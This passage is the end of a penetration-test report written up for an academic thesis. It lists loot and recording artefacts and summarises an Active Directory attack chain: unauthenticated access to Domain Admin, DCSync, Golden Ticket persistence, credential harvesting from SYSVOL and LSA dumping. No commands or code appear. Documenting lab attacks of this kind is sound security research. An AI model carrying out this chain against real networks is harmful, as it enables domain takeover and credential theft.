    ├── _loot/       (calling-card content + side artefacts)
    └── videos|images|logs/
```

**Total on disk:** 7.0 GB · 62 recordings (1 pipeline test + 61 attack) · 124 still images · 62 logs · 8 phase manifests + this final report.

---

## 11. Mission status

✅ **The mission is complete.** Every phase has its `MANIFEST.md`. Every recording has been audited and either confirmed clean or re-recorded. Every helper script, every loot file, every wordlist used is on disk for reproducibility. The credential trove, the persistence ticket, the cross-domain trust observations, the defensive controls observed, and the post-compromise capability demonstrations are all documented and cross-referenced.

The thesis package now contains, in narrative order:

1. **4.1 → 4.4**: how an unauthenticated attacker reaches Domain Admin on the north child domain — five techniques chained.
2. **4.5**: how that DA hardens into permanent control via DCSync + Golden Ticket, and what stopped us at forest root (two real defences).
3. **4.6**: Windows-side visual proof — including a real Windows Server 2019 desktop screenshot taken via RDP from a SYSVOL-harvested cred.
4. **4.7**: bonus committee-grade capability demonstrations — add/remove DA, dump roster, map trusts, read audit log, persist, write files, dump LSA — every one of them paired with a Windows-formatted output as visual evidence.

The collected material is ready to feed into the thesis "From Vulnerability to Control" without further pentest work needed. **Hand-off can begin.**
